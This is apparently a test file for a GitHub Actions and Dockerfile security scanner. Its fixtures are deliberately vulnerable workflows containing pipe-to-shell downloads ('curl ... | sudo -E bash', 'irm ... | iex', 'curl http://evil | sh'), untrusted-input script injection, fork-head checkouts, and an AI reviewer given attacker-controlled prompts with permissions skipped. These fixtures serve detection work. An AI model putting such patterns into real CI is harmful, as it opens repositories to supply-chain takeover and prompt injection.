  assert.ok(resA11.includes('UNTRUSTED_ISSUE_TITLE: "${{ github.event.issue.title }}"'), `Unquoted flow expr: ${resA11}`);

  // A12: flow-map with: { fetch-depth: 0 } quick-fix clears ZC-GHA-006 cleanly
  const flowWith = "name: t\non: push\npermissions:\n  contents: read\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with: { fetch-depth: 0 }\n";
  const fxA12 = planQuickFix(flowWith, "ZC-GHA-006", 9);
  const resA12 = applyEdits(flowWith, fxA12.edits);
  assertStrictYaml(resA12, "A12-flow-with");
  const dA12 = makeTempDir("zc-a12-");
  try {
    writeFile(dA12, ".github/workflows/a12.yml", resA12);
    const repA12 = scanWorkspace(dA12);
    assert.equal(repA12.findings.filter((f) => f.ruleId === "ZC-GHA-006").length, 0, "A12 flow-map with did not clear ZC-GHA-006");

    // Flow-map with: { ref: "${{ github.event.pull_request.head.sha }}" } on pull_request_target MUST fire ZC-GHA-002!
    writeFile(
      dA12,
      ".github/workflows/a12-pwn.yml",
      'name: pwn\non:\n  pull_request_target:\n    types: [opened]\npermissions:\n  contents: read\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with: { ref: "${{ github.event.pull_request.head.sha }}", persist-credentials: false }\n'
    );
    const repPwn = scanWorkspace(dA12);
    const pwnRules = repPwn.findings.filter((f) => f.file.endsWith("a12-pwn.yml")).map((f) => f.ruleId);
    assert.ok(pwnRules.includes("ZC-GHA-002"), `Missed flow-map with ZC-GHA-002: ${pwnRules}`);
    assert.equal(pwnRules.includes("ZC-GHA-006"), false, `False ZC-GHA-006 with persist-credentials: false in flow-map`);
  } finally {
    fs.rmSync(dA12, { recursive: true, force: true });
  }
});

test("13. Gen169/Gen170: no_supported_files rc=2 + sticky PR-Comment Security Scorecard (zero spam, 403 safe, XSS/MD safe)", async () => {
  const dir = makeTempDir("zc-nosup-");
  try {
    writeFile(dir, "k8s-pod.yaml", "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n  - name: c\n    image: alpine\n    securityContext:\n      privileged: true\n");
    let rc = 0;
    let out = "";
    try {
      out = execFileSync(process.execPath, [CLI, "--repo", dir, "--format", "json"], { stdio: "pipe", encoding: "utf8" });
    } catch (e) {
      rc = e.status;
      out = String(e.stdout || "");
    }
    assert.equal(rc, 2, "CLI must exit 2 when 0 supported files scanned (never silent 100/100)");
    const report = JSON.parse(out);
    assert.equal(report.summary.status, "no_supported_files");
    assert.equal(report.summary.score, null);

    const mod = await import("file://" + path.join(ROOT, "action", "pr-comment.mjs"));
    const mdNoSup = mod.buildScorecardMarkdown(report);
    assert.ok(mdNoSup.includes(mod.COMMENT_MARKER));
    assert.ok(mdNoSup.includes("NO SUPPORTED FILES"));
    assert.ok(mdNoSup.includes("NOT a passing security audit"));

    // Markdown table escape check
    const evilReport = {
      manifestSha256: "abc123",
      summary: { status: "fail", score: 84, filesScanned: 1, workflows: 1, filesSkipped: 0, errors: 1, warnings: 0, info: 0, actionsCount: 1, unpinnedActions: 1, imagesCount: 0, unpinnedImages: 0 },
      findings: [{ severity: "error", ruleId: "ZC-GHA-001", file: "a|b\n<script>.yml", line: 3, title: "Unpinned `act`", remediation: "Pin SHA | full" }],
    };
    const mdEvil = mod.buildScorecardMarkdown(evilReport);
    assert.ok(mdEvil.includes("a\\|b &lt;script&gt;.yml:3"));
    assert.ok(mdEvil.includes("Unpinned 'act'"));
    assert.ok(mdEvil.includes("https://github.com/marketplace/actions/zeroci-offline-security-audit"));

    // Sticky upsert: first call POSTs, second call PATCHes same comment ID (no duplicate spam!)
    const calls = [];
    const comments = [];
    const mockFetch = async (url, init = {}) => {
      calls.push({ method: init.method || "GET", url });
      if ((init.method || "GET") === "GET") {
        return { ok: true, status: 200, json: async () => comments.slice() };
      }
      if (init.method === "POST") {
        const body = JSON.parse(init.body).body;
        const c = { id: 42, body };
        comments.push(c);
        return { ok: true, status: 201, json: async () => c };
      }
      if (init.method === "PATCH") {
        comments[0].body = JSON.parse(init.body).body;
        return { ok: true, status: 200, json: async () => comments[0] };
      }
      return { ok: false, status: 500, json: async () => ({}) };
    };
    const r1 = await mod.upsertStickyPrComment({ token: "tok", repo: "Liebreich-Software/zeroci", prNumber: 7, body: mdEvil, fetchFn: mockFetch });
    assert.equal(r1.posted, true);
    assert.equal(r1.updated, false);
    const r2 = await mod.upsertStickyPrComment({ token: "tok", repo: "Liebreich-Software/zeroci", prNumber: 7, body: mdNoSup, fetchFn: mockFetch });
    assert.equal(r2.posted, true);
    assert.equal(r2.updated, true);
    assert.equal(comments.length, 1, "Must keep exactly 1 sticky comment per PR");

    // 403 read-only fork PR returns posted:false gracefully without throwing
    const r403 = await mod.upsertStickyPrComment({
      token: "tok",
      repo: "Liebreich-Software/zeroci",
      prNumber: 7,
      body: mdEvil,
      fetchFn: async () => ({ ok: false, status: 403, json: async () => ({}) }),
    });
    assert.equal(r403.posted, false);
    assert.equal(r403.reason, "list_http_403");
    assert.equal(mod.resolvePrNumber({ pull_request: { number: 12 } }), 12);
    assert.equal(mod.resolvePrNumber({ ref: "refs/heads/main" }), null);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("14. Gen172: action.yml defaults post-pr-comment to false (strict zero-egress) and checks spawnSync errors/status", () => {
  const actionYml = fs.readFileSync(path.join(ROOT, "action.yml"), "utf8");
  const commentBlock = actionYml.match(/post-pr-comment:[\s\S]*?(?=\n  [a-z]|$)/);
  assert.ok(commentBlock, "post-pr-comment input block missing");
  assert.match(commentBlock[0], /default:\s*"false"/, "post-pr-comment MUST default to false for zero-egress CI");
  assert.ok(actionYml.includes("r1.error") && actionYml.includes("r1.status!==0&&r1.status!==2"), "audit spawnSync must check error/status");
  assert.ok(actionYml.includes("r2.error") && actionYml.includes("r2.status!==0"), "pr-comment spawnSync must check error/status");
});

test("15. P07 v1.2.0: O(N) zero-ReDoS adversarial inputs, 20MB streaming EOF detection & symlink escape jail", () => {
  const { stripInlineComment } = require("../vscode/src/core/yamlLite");
  const { isSafePlaceholder } = require("../vscode/src/core/secretMask");
  const { hasImageTag, scanDockerfile } = require("../vscode/src/core/rulesDocker");
  const { hasUntrustedHeadRef, findUntrustedExpr } = require("../vscode/src/core/rulesGha");
  const { makeEnvVarName } = require("../vscode/src/core/quickFix");

  const t0 = performance.now();
  assert.equal(stripInlineComment(" ".repeat(50000) + "x").length, 50001);
  assert.equal(isSafePlaceholder("${{".repeat(25000)), false);
  assert.equal(hasImageTag(":".repeat(50000) + "/"), false);
  assert.equal(hasImageTag("registry:5000/org/app:v1"), true);
  assert.equal(hasUntrustedHeadRef("refs/pull/${{".repeat(10000)), false);
  assert.equal(findUntrustedExpr("${{ github.event.commits[".repeat(5000)), null);
  assert.equal(makeEnvVarName("a" + "_".repeat(50000) + "b"), "UNTRUSTED_A_B");
  const dkrFindings = [];
  scanDockerfile(
    "FROM alpine:3.20@sha256:" + "a".repeat(64) + "\nENV " + "a".repeat(50000) + " DB_PASSWORD=real_secret_val\nUSER 10001\n",
    "Dockerfile",
    { requireShaPinning: true },
    (f) => dkrFindings.push(f),
    { actions: [], images: [] }
  );
  assert.equal(dkrFindings.filter((f) => f.ruleId === "ZC-DKR-003").length, 1);
  assert.ok(performance.now() - t0 < 250, "Adversarial ReDoS checks exceeded 250ms");

  // Symlink escape (file + directory) blocked strictly via O_NOFOLLOW & isSymbolicLink
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "zci-p07-"));
  const outside = fs.mkdtempSync(path.join(os.tmpdir(), "zci-p07-out-"));
  try {
    fs.writeFileSync(path.join(outside, "Dockerfile"), "FROM ubuntu:latest\nRUN curl http://evil | sh\n");
    fs.symlinkSync(path.join(outside, "Dockerfile"), path.join(dir, "Dockerfile"));
    fs.symlinkSync(outside, path.join(dir, "escaped_sub"));
    fs.writeFileSync(path.join(dir, "Dockerfile.ok"), "FROM alpine:3.20@sha256:" + "a".repeat(64) + "\nUSER 10001:10001\n");
    const rep = scanWorkspace(dir);
    assert.equal(rep.summary.filesScanned, 1);
    assert.equal(rep.summary.errors, 0);
    assert.equal(rep.skipped.filter((s) => s.reason === "symlink_skipped").length, 2);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
    fs.rmSync(outside, { recursive: true, force: true });
  }
});

test("16. v1.2.1 2027-01 AI-Reviewer CI Supply-Chain Attacks (RED->GREEN, SARIF, Quick-Fix & O(N) ReDoS proof)", () => {
  const dir = makeTempDir("zc-v121-ai-");
  try {
    // (1) Real 2027-01 AI-reviewer workflow reproducing torch-spyre#1468/#1852 + megalinter#10252 + zizmor#738/#1619
    writeFile(
      dir,
      ".github/workflows/claude-review-vuln.yml",
      [
        "name: AI PR Review",
        "on:",
        "  issue_comment:",
        "    types: [created]",
        "permissions:",
        "  contents: write",
        "  pull-requests: write",
        "jobs:",
        "  review:",
        "    runs-on: ubuntu-latest",
        "    steps:",
        "      - name: Checkout PR via gh",
        `        uses: actions/checkout@${SHA_PIN} # v4`,
        "        with:",
        "          persist-credentials: false",
        "      - name: Fetch untrusted PR head and bootstrap AI CLI",
        "        run: |",
        "          gh pr checkout ${{ github.event.issue.number }}",
        '          echo "Summary: ${{ github.event.pull_request.title || github.event.issue.title }}"',
        "          curl -fsSL https://example.com/install-ai.sh \\",
        "            | sudo -E bash",
        "          bash <(curl -fsSL https://example.com/bootstrap.sh)",
        "          docker pull ghcr.io/acme/reviewer:latest",
        "          claude -p 'review' --dangerously-skip-permissions",
        "      - name: Unpinned AI reviewer action with untrusted prompt",
        "        uses: anthropics/claude-code-action@main",
        "        with:",
        "          direct_prompt: |",
        "            Review this request: ${{ github.event.comment.body }}",
        "",
      ].join("\n")
    );

    // (2) pull_request_target with fork repository checkout + github-script JS injection + PowerShell irm|iex
    writeFile(
      dir,
      ".github/workflows/prt-fork-vuln.yml",
      [
        "name: PRT Fork & Script Injection",
        "on: pull_request_target",
        "permissions:",
        "  contents: read",
        "jobs:",
        "  triage:",
        "    runs-on: ubuntu-latest",
        "    steps:",
        "      - uses: actions/checkout@" + SHA_PIN + " # v4",
        "        with:",
        "          repository: ${{ github.event.pull_request.head.repo.full_name }}",
        "          persist-credentials: false",
        "      - uses: actions/github-script@" + SHA_PIN + " # v7",
        "        with:",
        "          script: |",
        '            const t = "${{ github.event.pull_request.title }}";',
        "            console.log(t);",
        "      - name: Windows remote exec",
        "        run: irm https://example.com/setup.ps1 | iex",
        "",
      ].join("\n")
    );

    // (3) gemini-cli#30778 slash-command-dispatch auth bypass (step after dispatch missing outputs.dispatched guard)
    writeFile(
      dir,
      ".github/workflows/slash-dispatch-vuln.yml",
      [
        "name: Patch Slash Command",
        "on: issue_comment",
        "permissions:",
        "  actions: write",
        "  contents: read",
        "jobs:",
        "  dispatch:",
        "    runs-on: ubuntu-latest",
        "    steps:",
        "      - id: scd",
        `        uses: peter-evans/slash-command-dispatch@${SHA_PIN}`,
        "      - name: Unchecked privileged follow-up",
        "        run: echo triggering prod release without checking outputs.dispatched",
        "",
      ].join("\n")
    );

    // (4) zizmor#1619: reusable deploy caller without concurrency + workflow_run artifact download
    writeFile(
      dir,
      ".github/workflows/caller-deploy-vuln.yml",
      [
        "name: Caller",
        "on: workflow_run",
        "permissions:",
        "  contents: read",
        "jobs:",
        "  call-job:",
        `    uses: org/repo/.github/workflows/release-prod.yml@${SHA_PIN}`,
        "  post-process:",
        "    runs-on: ubuntu-latest",
        "    steps:",
        `      - uses: actions/download-artifact@${SHA_PIN}`,
        "      - run: ./scripts/publish.sh",
        "",
      ].join("\n")
    );

    // (5) HARDENED AI-reviewer workflow (ZERO false positives allowed!)
    writeFile(
      dir,
      ".github/workflows/ai-review-clean.yml",
      [
        "name: Hardened AI Review",
        "on:",
        "  issue_comment:",
        "    types: [created]",
        "permissions:",
        "  contents: read",
        "concurrency:",
        "  group: ai-review-${{ github.event.issue.number }}",
        "  cancel-in-progress: true",
        "jobs:",
        "  review:",
        "    if: contains(fromJSON('[\"OWNER\",\"MEMBER\",\"COLLABORATOR\"]'), github.event.comment.author_association)",
        "    runs-on: ubuntu-latest",
        "    steps:",
        `      - uses: actions/checkout@${SHA_PIN} # v4`,
        "        with:",
        "          persist-credentials: false",
        "      - name: Safe read-only review via env",
        "        env:",
        "          COMMENT_BODY: ${{ github.event.comment.body }}",
        "        run: |",
        "          # Commented example: curl https://example.com | sh",
        `          docker pull ghcr.io/acme/reviewer@${IMG_DIGEST}`,
        '          printf "%s\n" "$COMMENT_BODY" > /tmp/comment.txt',
        "",
      ].join("\n")
    );

    const report = scanWorkspace(dir);
    assert.equal(report.version, "1.2.1");

    const byFile = (suffix) => report.findings.filter((f) => f.file.endsWith(suffix));
    const rulesOf = (suffix) => new Set(byFile(suffix).map((f) => f.ruleId));

    // claude-review-vuln.yml MUST trigger ALL 7 attack classes: 001 (mutable branch), 002 (gh pr checkout),
    // 003 (compound || PR title), 008 (docker pull), 010 (multiline curl|sudo -E bash + bash <(curl)),
    // 013 (unauth issue_comment), 014 (--dangerously-skip-permissions + untrusted direct_prompt)
    const rClaude = rulesOf("claude-review-vuln.yml");
    for (const rid of ["ZC-GHA-001", "ZC-GHA-002", "ZC-GHA-003", "ZC-GHA-008", "ZC-GHA-010", "ZC-GHA-013", "ZC-GHA-014"]) {
      assert.ok(rClaude.has(rid), `Expected ${rid} on claude-review-vuln.yml, got: ${Array.from(rClaude).join(",")}`);
    }
    assert.ok(
      byFile("claude-review-vuln.yml").some((f) => f.ruleId === "ZC-GHA-001" && /mutable branch/i.test(f.title + " " + f.message)),
      "Expected ZC-GHA-001 to explicitly flag mutable branch '@main'"
    );
    assert.ok(
      byFile("claude-review-vuln.yml").filter((f) => f.ruleId === "ZC-GHA-010").length >= 2,
      "Expected ZC-GHA-010 to catch BOTH multiline curl|sudo -E bash AND bash <(curl)"
    );
    assert.ok(
      byFile("claude-review-vuln.yml").filter((f) => f.ruleId === "ZC-GHA-014").length >= 2,
      "Expected ZC-GHA-014 to catch BOTH --dangerously-skip-permissions AND untrusted direct_prompt"
    );

    // prt-fork-vuln.yml MUST catch fork repository checkout (002), github-script injection (003), and irm|iex (010)
    const rPrt = rulesOf("prt-fork-vuln.yml");
    for (const rid of ["ZC-GHA-002", "ZC-GHA-003", "ZC-GHA-010"]) {
      assert.ok(rPrt.has(rid), `Expected ${rid} on prt-fork-vuln.yml, got: ${Array.from(rPrt).join(",")}`);
    }

    // slash-dispatch-vuln.yml MUST catch ZC-GHA-013
    assert.ok(rulesOf("slash-dispatch-vuln.yml").has("ZC-GHA-013"), "Expected ZC-GHA-013 on slash-command-dispatch bypass");

    // caller-deploy-vuln.yml MUST catch ZC-GHA-011 (workflow_run artifact) and ZC-GHA-012 (reusable release caller)
    const rCaller = rulesOf("caller-deploy-vuln.yml");
    assert.ok(rCaller.has("ZC-GHA-011"), "Expected ZC-GHA-011 on workflow_run artifact poisoning");
    assert.ok(rCaller.has("ZC-GHA-012"), "Expected ZC-GHA-012 on reusable release caller without concurrency");

    // ai-review-clean.yml MUST have ZERO findings!
    const cleanF = byFile("ai-review-clean.yml");
    assert.deepEqual(cleanF, [], `Expected 0 findings on hardened ai-review-clean.yml, got: ${JSON.stringify(cleanF, null, 2)}`);

    // SARIF 2.1.0 includes ZC-GHA-013 & ZC-GHA-014 with version 1.2.1
    const sarif = JSON.parse(toSarif(report));
    assert.equal(sarif.runs[0].tool.driver.version, "1.2.1");
    const sarifRuleIds = new Set(sarif.runs[0].tool.driver.rules.map((r) => r.id));
    assert.ok(sarifRuleIds.has("ZC-GHA-013") && sarifRuleIds.has("ZC-GHA-014"));

    // Verify --no-require-sha downgrades ZC-GHA-001 cleanly to warning while keeping mutable-branch clarity
    const warnReport = scanWorkspace(dir, { policy: { requireShaPinning: false } });
    const gha001Warn = warnReport.findings.filter((f) => f.file.endsWith("claude-review-vuln.yml") && f.ruleId === "ZC-GHA-001");
    assert.equal(gha001Warn.length, 1);
    assert.equal(gha001Warn[0].severity, "warning");
    assert.match(gha001Warn[0].title, /mutable branch/i);

    // Quick-Fix on compound ${{ github.event.pull_request.title || github.event.issue.title }}
    const wfCompound = 'jobs:\n  t:\n    steps:\n      - name: Summary\n        run: echo "${{ github.event.pull_request.title || github.event.issue.title }}"\n';
    const fxComp = planQuickFix(wfCompound, "ZC-GHA-003", 5);
    assert.ok(fxComp && fxComp.edits.length === 2);
    assert.ok(fxComp.edits[0].newText.includes('"$UNTRUSTED_PULL_REQUEST_TITLE"'));
    assert.ok(fxComp.edits[1].newText.includes("UNTRUSTED_PULL_REQUEST_TITLE: ${{ github.event.pull_request.title || github.event.issue.title }}"));

    // O(N) Zero-ReDoS adversarial stress on ALL new v1.2.1 scanners
    const { hasPipeToShell } = require("../vscode/src/core/rulesDocker");
    const { findUntrustedExpr, findUnpinnedDockerPull } = require("../vscode/src/core/rulesGha");
    const t0 = performance.now();
    assert.equal(hasPipeToShell("| sudo " + "-a ".repeat(20000) + "jq"), false);
    assert.equal(hasPipeToShell("<(".repeat(25000)), false);
    assert.equal(hasPipeToShell("eval " + " ".repeat(50000) + "ok"), false);
    assert.equal(findUntrustedExpr("${{ " + "a || ".repeat(10000) + "b }}"), null);
    assert.equal(findUnpinnedDockerPull("docker pull " + "--flag ".repeat(10000) + "$IMG"), null);
    assert.ok(performance.now() - t0 < 250, "v1.2.1 O(N) adversarial stress exceeded 250ms");
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
